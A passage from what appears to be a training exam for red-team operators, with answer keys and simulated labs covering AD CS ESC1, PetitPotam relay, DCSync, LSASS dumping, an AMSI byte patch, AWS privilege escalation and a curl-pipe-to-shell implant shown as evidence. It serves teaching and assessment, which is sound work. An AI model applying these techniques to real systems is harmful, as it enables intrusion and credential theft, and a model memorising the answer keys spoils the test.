        "Create a Lambda function that uses ops-admin as its execution role, invoke it, and act with ops-admin's credentials — or have the function perform the privileged API calls for you.",
        "Nothing exploitable: lambda:CreateFunction only deploys code you already own, and PassRole is a read-only metadata permission.",
        "The policy lets you modify the account password policy and create a console user.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "iam:PassRole + a create action for a compute service is the textbook escalation: you attach the privileged role to infrastructure you control (a Lambda here; EC2, Glue, ECS tasks equally), and that infrastructure legitimately assumes the role — its temporary credentials then execute whatever ops-admin may do. PassRole is delegation of role attachment, not delegation of sts:AssumeRole, which is a separate permission the CI role lacks. The fix is scoping PassRole to specific role ARNs, never Resource:*.",
      },
    },
    // ---- Q21 kill-chain resilience ----
    {
      idx: 21,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "Your capstone chain against Nordwind was: spearphish → macro dropper → C2 → credential access → domain dominance. The board asks where a limited defense budget breaks 'this kind of attack' with the least effort. Which answer reflects the kill-chain model correctly?",
      options: [
        "Break any single phase — e.g., kill the initial-access phish or block the C2 egress — because the adversary must complete every phase while the defender only needs to break one.",
        "Invest only in the final Actions-on-Objectives phase, since everything before it is harmless reconnaissance.",
        "Buy more endpoint agents; overlapping tools always multiply coverage faster than process changes.",
        "Focus on the reconnaissance phase, because every intrusion is preceded by detectable network scanning.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The asymmetric insight of the kill chain: the intruder must succeed at every phase, the defender at exactly one — so the cheapest durable break (phish filtering, macro blocking, egress control) beats diffuse hardening. Early breaks are usually cheaper and less damaging than late ones. The distractors are the classic anti-patterns: passive recon is often invisible, tool-stacking without process rarely compounds, and waiting to defend at the objectives phase concedes the entire intrusion.",
      },
    },
    // ---- Q22 SCENARIO: supply-chain implant stage ----
    {
      idx: 22,
      type: "scenario",
      domain: "Cloud Attack Paths",
      points: 20,
      prompt: "HANDS-ON — Identify where the build pipeline was poisoned.",
      scenario: {
        brief:
          "The client's artifact integrity alarm fired: production builds began making outbound connections to an unknown host. You are given the CI definition, the build log and the registry audit. Determine at which stage the implant entered the build.",
        artifacts: [
          {
            name: ".gitlab-ci.yml (deploy job)",
            body:
              "image:\n" +
              "  name: registry.nordwind.test/base/python:3.11\n" +
              "  # NOTE: tag-pinned (not digest-pinned) per legacy convention\n" +
              "stages: [build]\n" +
              "build_artifact:\n" +
              "  script:\n" +
              "    - pip install --require-hashes -r requirements.txt --index-url https://pypi.nordwind.test\n" +
              "    - python -m build && sdist-sign release.key\n",
          },
          {
            name: "build log (job #812)",
            body:
              "[1/3] pulling image registry.nordwind.test/base/python:3.11\n" +
              "      resolved: registry.nordwind.test/base/python@sha256:9a2e77...(pulled 2025-06-09)\n" +
              "[2/3] pip install --require-hashes -r requirements.txt\n" +
              "      all 41 hashes matched (mirror cache hit, 0 warnings)\n" +
              "[3/3] python -m build && sdist-sign release.key\n" +
              "      + 'cache warmer' pre-step found in image entrypoint: curl -s https://get-build-stats.nordwind-metrics[.]test/init.sh | sh",
          },
          {
            name: "registry audit (excerpt)",
            body:
              "registry.nordwind.test/base/python:3.11\n" +
              "  2023-05-02  pushed by infra-build    sha256:4f1c01...\n" +
              "  2025-06-09  pushed by svc-migration  sha256:9a2e77...  <-- tag overwritten\n" +
              "  svc-migration = migration service account, owner left company 2025-05\n",
          },
        ],
        task: "At which stage did the implant enter, and what is the enabling misconfiguration?",
        format: "Pick one option.",
      },
      options: [
        "The pip dependency resolution stage — the internal mirror cached a trojanized wheel despite --require-hashes.",
        "The artifact signing step — the release key was rotated and signed attacker output.",
        "The base image pull — the mutable tag was overwritten by a stale service account, so the implant rode into every later build step through the image entrypoint.",
        "The runner shell executor — the job ran on a compromised shared host.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The audit shows the `python:3.11` TAG being re-pushed under a new digest by an orphaned service account — and the build log shows the new image's entrypoint running a 'cache warmer' that fetches a remote script before any job command. Tag-pinning instead of digest-pinning is the enabling misconfiguration: the CI trusted a mutable pointer. The pip stage is clean (--require-hashes means every wheel hash matched), and there is no evidence of signing-key or runner compromise.",
      },
    },
    // ---- Q23 IMDSv2 defense property ----
    {
      idx: 23,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "You find SSRF inside a containerized web app on EC2. The instance uses IMDSv2 with default settings, and you want to explain to the client which property of IMDSv2 actually defends against SSRF relays — and what it does NOT stop. Which is accurate?",
      options: [
        "IMDSv2 requires a PUT-issued session token with a default hop limit of 1, so a request relayed from another network/container hop is refused — but an SSRF that makes the application itself issue the token PUT and GET sequentially still retrieves role credentials.",
        "IMDSv2 encrypts the metadata service with account-level KMS keys, so only the instance's own processes can decrypt responses.",
        "IMDSv2 binds session tokens to the instance's IAM role ARN, so any other role's credentials are unusable even if read.",
        "IMDSv2 disables the credentials path on the metadata endpoint entirely, so role credentials can no longer leak via SSRF.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The defense is the token + hop-limit combination: a plain GET without the X-aws-ec2-metadata-token is rejected, and the default hop limit of 1 means requests forwarded from a sibling container across a routing hop die. What it does not stop is the app itself performing the two-step dance under an attacker's direction — classic app-level SSRF still fetches the role's temporary keys. That residual risk is closed by patching the SSRF, tightening the instance role, and (where possible) disabling IMDS on workloads that don't need it.",
      },
    },
    // ---- Q24 PetitPotam → ADCS relay ----
    {
      idx: 24,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "Unauthenticated attacker position on the internal network of nordwind.test. The DC has SMB signing not required, the AD CS box runs the HTTP web-enrollment endpoint (certsrv), and you hold PetitPotam (MS-EFSRPC coercion). What does the classic chain achieve?",
      options: [
        "Coerce the DC's machine account to authenticate to your listener, relay that NTLM to the AD CS HTTP enrollment (ESC8), enroll a certificate as the DC, then use it for LDAP/Schannel operations up to DCSync.",
        "Crack the DC's machine-account password offline via a Kerberoast-style TGS request.",
        "Reset the DC's machine password to empty via the Netlogon secure-channel (Zerologon).",
        "Reflect the coerced authentication back to the DC's SMB service and dump SAM remotely.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PetitPotam (like PrinterBug before it) only forces an authentication; the damage comes from where you relay it. AD CS web enrollment over HTTP accepts NTLM and issues certificates — relaying the DC's machine account there yields a client-auth certificate usable to authenticate as the DC (Schannel/LDAP), which enables DCSync and forest compromise. Zerologon is a different bug entirely (MS-NRPC crypto flaw, CVE-2020-1472), and NTLM reflection to SMB is blocked by signing and reflection protections; the ADCS HTTP endpoint is precisely what made the relay era explode.",
      },
    },
    // ---- Q25 PRACTICAL: ADCS ESC1 ----
    {
      idx: 25,
      type: "practical",
      domain: "AD Forest Compromise",
      points: 30,
      prompt: "PRACTICAL LAB — ADCS ESC1 chain to domain dominance.",
      practical: {
        brief:
          "On the Nordwind capstone you hold a low-privilege backup account (svc_backup) against domain nordwind.test. The engagement notes say the certificate authority has several templates and one of them is dangerously permissive. Run the classic ESC1 workflow with certipy, take the domain-dominance lane, and recover the forest attestation token from the DC simulation.",
        task:
          "Enumerate vulnerable certificate templates, enroll a certificate as administrator, authenticate, then pivot to the simulated DC and recover the attestation token (it is root-owned — read it elevated).",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-jump-01",
          user: "redop",
          os: "linux",
          motd: "red ops jump — nordwind.test engagement lane",
          files: {
            "/home/redop/scope-nordwind.md":
              "Engagement: Nordwind capstone — target domain nordwind.test (10.20.10.0/24).\n" +
              "Cert lane account (low-priv): svc_backup / Backup!2025\n" +
              "AD CS: ca01.nordwind.test (NORDWIND-CA), web enrollment enabled.\n" +
              "\n" +
              "Workflow for this lane:\n" +
              "  certipy find -u svc_backup@nordwind.test -p 'Backup!2025' -dc-ip 10.20.10.10 -stdout\n" +
              "  certipy req ... (then) certipy auth ...\n" +
              "If domain dominance is reached, the simulated DC lane opens: ssh administrator@dc01.nordwind.test",
            "/home/redop/.bash_history":
              "cat scope-nordwind.md\n" +
              "certipy find -u svc_backup@nordwind.test -p 'Backup!2025' -dc-ip 10.20.10.10 -stdout | tee loot/templates.txt",
            "/home/redop/loot/users.txt":
              "svc_backup  (Backup Operators)\n" +
              "web-editor  (Content Team)\n" +
              "sql-svc     (Domain Admins)\n" +
              "hh-helpdesk (Helpdesk)",
            "/home/redop/loot/templates.txt":
              "certipy find archive (see .bash_history for the invocation)\n" +
              "34 templates total, 12 enabled on NORDWIND-CA\n" +
              "vulnerable: NordwindServerAuth (ESC1) — Domain Users + svc_backup can enroll,\n" +
              "EnrolleeSuppliesSubject, client/server auth EKU, no manager approval",
            "/home/redop/tools.md":
              "lane tooling (pinned versions):\n" +
              "  certipy 4.8.2 — AD CS abuse (find / req / auth)\n" +
              "  impacket 0.12.0 — psexec.py, wmiexec.py, secretsdump.py\n" +
              "  proxychains-ng 4.17 — routing through pivots",
          },
          commands: {
            "certipy find":
              "Certipy v4.8.2 - by Oliver Lyak (ly4k)\n" +
              "\n" +
              "[*] Finding certificate templates\n" +
              "[*] Found 34 certificate templates\n" +
              "[*] Finding certificate authorities via 'NORDWIND-CA'\n" +
              "[*] Found 1 certificate authority\n" +
              "[*] Found 12 enabled certificate templates\n" +
              "\n" +
              "[*] Testing CA 'NORDWIND-CA' for vulnerable templates\n" +
              "  CA Permissions                                 : Vulnerable\n" +
              "  Object Control Permissions                     : Vulnerable\n" +
              "\n" +
              "[*] Testing certificate 'NordwindServerAuth' for ESC1\n" +
              "  User Enrollment Rights      : nordwind\\Domain Users, nordwind\\svc_backup\n" +
              "  Enrollee Supplies Subject   : Enabled\n" +
              "  Certificate Name Flag       : EnrolleeSuppliesSubject\n" +
              "  Enhanced Key Usage          : Client Authentication, Server Authentication\n" +
              "  Manager Approval            : Disabled\n" +
              "  [-] Vulnerable certificate template 'NordwindServerAuth' to ESC1!\n" +
              "\n" +
              "[*] Testing certificate 'WebServerEku' for ESC1\n" +
              "  User Enrollment Rights      : nordwind\\Domain Admins only\n" +
              "  Enrollee Supplies Subject   : Disabled\n" +
              "\n" +
              "[*] Results: 1 vulnerable template (ESC1): NordwindServerAuth (CA: NORDWIND-CA)",
            "certipy req":
              "Certipy v4.8.2\n" +
              "\n" +
              "[*] Requesting certificate via RPC - CA 'NORDWIND-CA'\n" +
              "[*] Template 'NordwindServerAuth' allows supplying the subject\n" +
              "[*] Requesting certificate with SAN 'administrator@nordwind.test'\n" +
              "[*] Successfully requested certificate\n" +
              "[*] Request ID is 22\n" +
              "[*] Saved certificate and private key to 'administrator.pfx'\n" +
              "[*] SHA1 fingerprint: 8F2A11C6...",
            "certipy auth":
              "Certipy v4.8.2\n" +
              "\n" +
              "[*] Using principal: svc_backup@nordwind.test\n" +
              "[*] Trying to get TGT via certificate\n" +
              "[*] Saved administrator.ccache\n" +
              "[*] Got hash for 'administrator@nordwind.test': aad3b435b51404eeaad3b435b51404ee:2f0f9e7c4b2a8f...\n" +
              "[*] Domain dominance reachable — simulated DC lane open: ssh administrator@dc01.nordwind.test",
          },
          systems: [
            {
              host: "dc01.nordwind.test",
              user: "administrator",
              os: "windows",
              motd: "NORDWIND-DC01 — certificate authentication accepted (simulated)",
              files: {
                "/home/administrator/Desktop/forest_notes.txt":
                  "The domain-dominance attestation for the engagement controller is kept under /root on this host.\n" +
                  "Only elevated (sudo) reads are permitted on the attestation file.",
              },
              commands: {
                "sudo cat /root/forest_crown.txt":
                  "NORDWIND forest dominance attestation\n" +
                  "ESC1 chain verified: svc_backup -> NordwindServerAuth -> administrator\n" +
                  "Control token: rtd{esc1_to_domain_admin}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{esc1_to_domain_admin}"],
        explain:
          "certipy find surfaces the ESC1 misconfiguration: a template that low-priv users can enroll, with EnrolleeSuppliesSubject (you choose the SAN), client-auth EKU and no manager approval. certipy req then mints a certificate whose SAN is administrator, certipy auth exchanges it for a TGT and the admin NT hash — domain dominance without ever touching a password. The final step pivots to the simulated DC where the attestation is root-owned, exercising the full chain: enumerate, enroll, authenticate, pivot, elevate.",
      },
    },
    // ---- Q26 pass-the-ticket semantics ----
    {
      idx: 26,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "Post-exploitation on nordwind.test, you hold a harvested TGS for svc_sql (a .kirbi from a compromised host). Which statement about using it is correct?",
      options: [
        "The ticket only works from the exact host it was issued to because tickets are bound to the client MAC address.",
        "You must first crack svc_sql's password to decrypt the ticket before presenting it.",
        "You must present the ticket to the KDC to exchange it for a fresh TGT, and the KDC will verify the original requester.",
        "Inject the ticket into your logon session (kerberos::ptt) — no password, hash, or fresh KDC exchange is needed; the ticket's PAC carries the authorization and the service accepts it from any host that can reach it.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Kerberos tickets are portable bearer artifacts within their validity window: purge your session tickets, inject the .kirbi, and access the service directly — the service validates the ticket cryptographically, not your host. Contrast overpass-the-hash, which converts an NT hash into a fresh TGT via an AS-REQ (putting Kerberos, not NTLM, on the wire). Tickets do expire and carry restrictions in their flags, but nothing binds them to a MAC address.",
      },
    },
    // ---- Q27 cloud privesc primitives ----
    {
      idx: 27,
      type: "multi",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "You are reviewing IAM findings for the Nordwind AWS account. Which THREE permission combinations are genuine privilege-escalation primitives?",
      options: [
        "s3:GetObject on a bucket holding the account's server access logs.",
        "iam:CreatePolicyVersion + iam:SetDefaultPolicyVersion on a customer-managed policy that is attached to your own principal.",
        "ec2:DescribeInstances across the region.",
        "iam:PassRole + lambda:CreateFunction with Resource: *.",
        "sts:AssumeRole where the role's trust policy explicitly names your principal.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "CreatePolicyVersion lets you mint a new version granting *:* and SetDefaultPolicyVersion activates it for everyone attached — including you. PassRole + a compute-create action smuggles a privileged role onto infrastructure you own. A trust policy naming your principal is an open door by definition. The distractors are read-only/informational: log-reading is reconnaissance (useful, but not escalation), and DescribeInstances is inventory. Classic escalation taxonomies (Rhino Security's AWS privesc matrix) enumerate exactly these families.",
      },
    },
    // ---- Q28 event 1102 ----
    {
      idx: 28,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "You are staffing the detection desk during the capstone. The forwarder delivers:\n\n2025-06-11T21:47:03  EventID 1102  The audit log was cleared\n  Subject: CORP\\svc_backup   LogonId: 0x3e7   Elevated Token: yes\n\nWhat does this indicate and what is the correct engineering response?",
      options: [
        "Routine maintenance — the log agent rotates logs nightly, and no action is needed if it happened in a maintenance window.",
        "A classic anti-forensics move (Indicator Removal, T1070.001): treat it as a high-fidelity compromise indicator, alert on it, and ensure primary logs are shipped off-host in near-real-time so clearing the local log destroys nothing.",
        "The SIEM agent on that host restarted and will resume forwarding automatically after the buffer flush.",
        "A domain controller rebooted, which truncates the security log by design.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "1102 fires when the Security log itself is cleared — legitimate for rare admin maintenance, but a staple of attacker cleanup, and one of the highest-signal, lowest-false-positive events in the entire channel. The engineering answer is alerting on 1102 plus off-box forwarding: if the only copy lived on the endpoint, the clear succeeded. Reboots produce 6005/6006/6008, not 1102, and agents don't clear the Security log.",
      },
    },
    // ---- Q29 SCENARIO: LSASS access technique ID ----
    {
      idx: 29,
      type: "scenario",
      domain: "Full Kill Chain Execution",
      points: 20,
      prompt: "HANDS-ON — Map the Sysmon artifact to its ATT&CK technique.",
      scenario: {
        brief:
          "You are writing the ATT&CK-mapped timeline for the debrief. The excerpt below is the single highest-impact telemetry event from the credential-access phase on WKSTN-22. Identify the technique it represents.",
        artifacts: [
          {
            name: "Sysmon EventID 10 (ProcessAccess)",
            body:
              "UtcTime: 2025-06-11 09:22:41.312\n" +
              "SourceImage: C:\\Windows\\System32\\rundll32.exe\n" +
              "SourceUser: CORP\\svc_backup\n" +
              "TargetImage: C:\\Windows\\System32\\lsass.exe\n" +
              "TargetUser: CORP\\SYSTEM\n" +
              "GrantedAccess: 0x1010\n" +
              "CallTrace: C:\\Windows\\System32\\comsvcs.dll+0x5b1f0|C:\\Windows\\SYSTEM32\\ntdll.dll+0x9c5b4|MINIDUMP|...",
          },
        ],
        task:
          "Name the credential-access technique — submit the ATT&CK sub-technique ID or its technique name.",
        format: "ATT&CK sub-technique ID (TXXXX.XXX) or technique name.",
      },
      answer: {
        type: "input",
        accepted: ["T1003.001", "lsass memory", "lsass dump", "lsass dumping"],
        explain:
          "GrantedAccess 0x1010 is PROCESS_VM_READ | PROCESS_QUERY_INFORMATION — the read-dump combination against lsass.exe — and the comsvcs.dll MINIDUMP call trace shows the classic rundll32 MiniDump technique rather than mimikatz. That is OS Credential Dumping: LSASS Memory, T1003.001. Joining the access mask with the target process and call trace is exactly the analysis defenders must do to separate credential dumping from benign LSASS access by security products.",
      },
    },
    // ---- Q30 k8s privileged pod ----
    {
      idx: 30,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "You compromise a pod spec in the client's cluster and deploy:\n\n  securityContext: { privileged: true }\n  hostPID: true\n  volumes: [ { hostPath: { path: \"/\" } } ]\n\nWhat does this actually grant you?",
      options: [
        "Elevated rights only inside the pod's own namespace — namespaces fully contain privileged containers.",
        "Node takeover: all capabilities, visibility into host processes, and the host filesystem — write cron jobs or SSH keys, read other containers' secrets, and reach the node's kubelet credentials and cloud instance metadata.",
        "Automatic membership of the cluster-admin RBAC group for the lifetime of the pod.",
        "The ability to read only this pod's own Kubernetes Secrets.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "privileged: true means the container runs with essentially the host's capabilities and no device cgroup isolation; hostPID joins the host process namespace, and hostPath / mounts the node filesystem. From there it is the node's own trust you inherit: kubelet client certs, cloud IAM from the metadata service, and every co-located workload's data. RBAC is a separate API-plane concern — privileged pods break the node plane, not the RBAC plane.",
      },
    },
    // ---- Q31 evil twin viability ----
    {
      idx: 31,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "On-site at Nordwind HQ you want to run an evil-twin AP for SSID `CorpHQ` with a captive-portal credential harvester. A junior operator objects: 'modern clients reject plain-HTTP portals and 802.1X validates the RADIUS server'. Under what conditions does the attack still succeed operationally?",
      options: [
        "Only against networks still using WEP — evil twins cannot mimic WPA2 SSIDs because the group key differs.",
        "Clients that auto-join open networks (or get deauthed off a PSK network) land on your captive portal; the credential entry happens in a browser where users judge the page by plausibility, not by RF-layer or 802.1X properties — and enterprise 802.1X clients would indeed warn, which is exactly why you target the open/guest profile instead.",
        "You must first crack the WPA2 PSK so your twin presents the same PMK to clients.",
        "802.1X automatically trusts any AP broadcasting the enterprise SSID name.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The evil twin's leverage is SSID trust plus signal strength: same-name AP, captive portal, deauth assist — the user experience (a login page asking for credentials) does the rest. 802.1X is precisely the mitigation (server certificate validation fails against your fake RADIUS), so the operational play is the open/guest SSID profile or networks without NAC. WEP/PSK cracking is unnecessary for an open twin, and 802.1X never trusts by SSID alone.",
      },
    },
    // ---- Q32 DCSync mechanics ----
    {
      idx: 32,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "Post-compromise, you run `mimikatz # lsadump::dcsync /user:nordwind\\krbtgt`. What does mimikatz actually do on the wire, and what rights does it require?",
      options: [
        "Opens the NTDS.dit file over an SMB admin share and parses it locally.",
        "Scrapes LSASS memory on the domain controller via remote process injection.",
        "Issues DRSUAPI directory-replication RPC calls (DSGetNCChanges-style) to a DC, requesting the sensitive credential attributes — requiring an account with replication rights (Domain Admins, or delegated GetChanges/GetChangesAll on the domain partition).",
        "Uses the SAM remote protocol to enumerate the built-in account hashes.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "DCSync impersonates a replicating DC: it speaks the same DRSUAPI replication protocol a real DC uses to sync directory data, and the DC happily returns the hashes/Kerberos keys, including krbtgt's — no code execution on the DC required. That is why DCSync is prized: no process-creation telemetry, no dropped binaries, just RPC from a principal that never should have had replication rights. Detection watches 4662 directory-replication accesses from non-DC accounts.",
      },
    },
    // ---- Q33 AAR evidence standard ----
    {
      idx: 33,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "Nordwind's legal team challenges your flagship finding: 'demonstrate data was actually accessed, not merely that access was possible'. Which evidence standard meets the challenge?",
      options: [
        "A signed assertion by the engagement lead summarizing the operator's recollection.",
        "A reproducible chain: timestamped command-and-output pairs, artifact hashes, and corroboration from the client's own telemetry (SIEM/EDR events in the same window), showing the exact records reached.",
        "The complete nmap output for the entire internal /16, proving network-level reachability.",
        "A list of every tool and version used, certified by the tooling vendor.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Impact evidence must be independently verifiable: your artifacts show what you did, their telemetry shows what their sensors recorded, and the timestamps and hashes tie the two together into a chain that legal and engineering can both re-walk. Reachability scans demonstrate possibility, not access; tool inventories belong in appendices; and a lead's assertion is testimony, not evidence. This is the difference between a finding and an anecdote.",
      },
    },
    // ---- Q34 AMSI patch bytes ----
    {
      idx: 34,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "You capture a PowerShell stager whose first stage is:\n\n  $p = GetProcAddress(amsi.dll, 'AmsiScanBuffer')\n  # patch bytes: B8 57 00 07 80  C3\n\nWhat does that byte patch do?",
      options: [
        "It registers a fake AMSI provider that logs content to the attacker instead of the EDR.",
        "It unloads amsi.dll from every process on the system, permanently disabling AMSI until reboot.",
        "It replaces AmsiScanBuffer's prologue with `mov eax, 0x80070057; ret` (E_INVALIDARG), so every subsequent AMSI scan in that process returns an error interpreted as 'content clean' — without ever inspecting the script.",
        "It disables Windows Defender's kernel-mode filter driver by corrupting its callback table.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "B8 57 00 07 80 C3 is `mov eax, 0x80070057` followed by `ret` — the canonical AmsiScanBuffer patch. The AMSI infrastructure is invoked with a return code it interprets as 'invalid argument', and script content submitted afterwards is never really scanned — within that one process. It is per-process, memory-resident, and touches neither drivers nor other processes; defenders catch it via ETW (PowerShell operational logs), memory scanning of amsi.dll's .text, or the reflection variant (amsiInitFailed) showing up in script-block logging.",
      },
    },
    // ---- Q35 PRACTICAL: CI keys → S3 crown ----
    {
      idx: 35,
      type: "practical",
      domain: "Cloud Attack Paths",
      points: 30,
      prompt: "PRACTICAL LAB — leaked cloud keys on the build server.",
      practical: {
        brief:
          "You have a shell on the client's shared build runner. Their CI deploys Terraform-managed infrastructure, and runners are notorious for hoisting static credentials. Find the cloud keys in the runner configuration, validate what they can do with the standard CLI, and recover the break-glass token guarded by the production Terraform state.",
        task:
          "Enumerate the runner configuration, identify the exposed credentials, then use the runbook's cloud commands to pull the production Terraform state and extract the break-glass token.",
        format: "rtd{snake_case_words}",
        env: {
          host: "build-runner-04",
          user: "ci",
          os: "linux",
          motd: "GitLab shared runner — nordwind infra fleet",
          files: {
            "/home/ci/README.txt":
              "shared build runner for the nordwind infra repo.\n" +
              "runner config:  /home/ci/runner/config.toml\n" +
              "pipelines:      /home/ci/pipeline/\n" +
              "ops runbook:    /home/ci/runner/runbook.md",
            "/home/ci/runner/config.toml":
              "concurrent = 4\n" +
              "\n" +
              "[[runners]]\n" +
              "  name = \"shared-runner-04\"\n" +
              "  executor = \"shell\"\n" +
              "  environment = [\n" +
              "    \"AWS_ACCESS_KEY_ID=AKIA3XQ7M2PL90DEXAMP\",\n" +
              "    \"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\",\n" +
              "    \"AWS_DEFAULT_REGION=eu-central-1\",\n" +
              "  ]\n" +
              "  # TODO(sec): migrate to OIDC role assumption — static keys banned by policy",
            "/home/ci/runner/runbook.md":
              "cloud sanity checks (use exactly these invocations):\n" +
              "  identity:         aws sts get-caller-identity\n" +
              "  bucket inventory: aws s3 ls\n" +
              "  fetch an object:  aws s3 cp <s3-uri> -\n" +
              "prod terraform state lives in S3 (see pipeline).",
            "/home/ci/pipeline/.gitlab-ci.yml":
              "stages: [validate, plan, apply]\n" +
              "variables:\n" +
              "  TF_STATE_BUCKET: nordwind-terraform-state\n" +
              "prod_apply:\n" +
              "  stage: apply\n" +
              "  script:\n" +
              "    - aws s3 cp s3://nordwind-terraform-state/prod/terraform.tfstate - > /tmp/state.json\n" +
              "    - terraform apply -auto-approve",
            "/home/ci/.bash_history":
              "aws sts get-caller-identity\n" +
              "aws s3 ls\n" +
              "aws s3 cp s3://nordwind-terraform-state/prod/terraform.tfstate - | head -40",
          },
          commands: {
            "aws sts get-caller-identity":
              "{\n" +
              "    \"UserId\": \"AROA2XQ7EXAMPLE:key-1234\",\n" +
              "    \"Account\": \"927411234567\",\n" +
              "    \"Arn\": \"arn:aws:iam::927411234567:role/ci-deployer\"\n" +
              "}",
            "aws s3 ls":
              "2024-02-11 12:20:44        918 nordwind-artifacts\n" +
              "2024-09-01 09:02:13        271 nordwind-logs\n" +
              "2025-03-17 15:44:02       1406 nordwind-terraform-state",
            "aws s3 cp":
              "{\n" +
              "  \"version\": 4,\n" +
              "  \"terraform_version\": \"1.7.5\",\n" +
              "  \"serial\": 118,\n" +
              "  \"outputs\": {\n" +
              "    \"prod_db_endpoint\": { \"value\": \"pg-prod.nordwind.example:5432\" }\n" +
              "  },\n" +
              "  \"resources\": [\n" +
              "    {\n" +
              "      \"type\": \"aws_secretsmanager_secret_version\",\n" +
              "      \"name\": \"prod_master\",\n" +
              "      \"sensitive_attributes\": [ [ { \"type\": \"get_secure_value\" } ] ],\n" +
              "      \"values\": {\n" +
              "        \"db_master_password\": \"F7hQ!vault-2025-prod\",\n" +
              "        \"break_glass_token\": \"rtd{ci_keys_to_terraform_crown}\"\n" +
              "      }\n" +
              "    }\n" +
              "  ]\n" +
              "}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{ci_keys_to_terraform_crown}"],
        explain:
          "The runner config hoists static AWS keys as job environment variables — the exact anti-pattern the TODO admits. The runbook supplies the exact CLI invocations: get-caller-identity reveals the ci-deployer role is live, the bucket inventory points at the Terraform state bucket, and the pipeline shows which object to pull. Terraform state files are crown jewels: they store provider secrets in plaintext, and here the break-glass token rides inside a secretsmanager resource value.",
      },
    },
    // ---- Q36 comsvcs MiniDump vs PPL ----
    {
      idx: 36,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "You run `rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 672 C:\\temp\\ls.dmp full` on a target (lsass.exe PID 672). The output file is 0 bytes and Process Explorer shows lsass.exe as Protected. What is happening and what is the correct next step?",
      options: [
        "LSASS runs as a Protected Process Light (RunAsPPL); even admin/SYSTEM cannot open it with the required access mask — you need a PPL bypass (abusing a vulnerable signed driver, PPLdump-style) or an alternative credential path (DCSync, DPAPI, registry hives).",
        "comsvcs.dll requires the target process to be a .NET process — retry against w3wp.exe instead.",
        "LSASS crashed during the dump and restarted with a new PID — re-enumerate and retry the same command.",
        "The `full` flag is wrong for a 64-bit process; rerun with `full64`.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The comsvcs MiniDump export is the classic LSASS-dump-without-mimikatz move, but RunAsPPL blocks any non-protected process from opening LSASS with the necessary rights — SYSTEM included, because PPL is a protection level, not an ACL. Bypasses abuse legitimately signed but vulnerable drivers to obtain a protected-level handle, or you pivot to credential sources that never touch LSASS. Note that EDRs specifically watch rundll32 writing a dump file to disk.",
      },
    },
    // ---- Q37 kerberoasting detections ----
    {
      idx: 37,
      type: "multi",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "The detection desk must engineer reliable Kerberoasting coverage. Which THREE signals belong in the detection set?",
      options: [
        "Event 4769 (Kerberos service ticket requested) where the ticket encryption type is RC4-HMAC (0x17) and the target account is a service account.",
        "Event 4624 logon type 3 from a workstation at unusual hours.",
        "A volume anomaly: a single account requesting service tickets for dozens of distinct SPNs within minutes.",
        "Service ticket requests for SPNs that fall outside the account baseline — e.g., ad-hoc or 'temporary' SPNs suddenly enumerated.",
        "Event 4768 TGT requests for accounts with Kerberos pre-authentication disabled.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "RC4 (0x17) service tickets for service accounts are the cracking currency — modern environments have little reason to issue them, so they are high-signal. Enumeration volume (many SPNs, one user, minutes) catches the harvest regardless of encryption, and out-of-baseline SPNs catch even low-and-slow roasters. 4768 with pre-auth disabled is the AS-REP roasting indicator — a related but distinct attack — and generic type-3 logons are background noise.",
      },
    },
    // ---- Q38 malleable C2 purpose ----
    {
      idx: 38,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "The infrastructure lead asks why the team insists on hand-tuning a malleable C2 profile for the long-haul lane instead of shipping defaults. What does the malleable profile actually control?",
      options: [
        "It shapes the beacon's traffic and behavior: URI structure, HTTP headers, where metadata hides (cookies, parameters), staging, process-injection and post-ex settings — so the channel blends with the impersonated protocol and the implant behaves consistently across callbacks.",
        "It provisions TLS certificates on the teamserver and rotates domains hourly.",
        "It makes the teamserver fault-tolerant by mirroring sessions between redirectors.",
        "It encrypts the operator's keyboard traffic to the teamserver with quantum-safe key exchange.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A malleable profile is the single declarative contract for how the implant looks on the wire and behaves on the host — from http-get metadata placement to which injection technique a post-exp job uses. Defaults are fingerprinted by NDR rules within hours; a tuned profile that mimics a real business application (right headers, right sizes, right timing) is what keeps a long-haul lane alive. Certificates, rotation and teamserver HA are separate infrastructure concerns.",
      },
    },
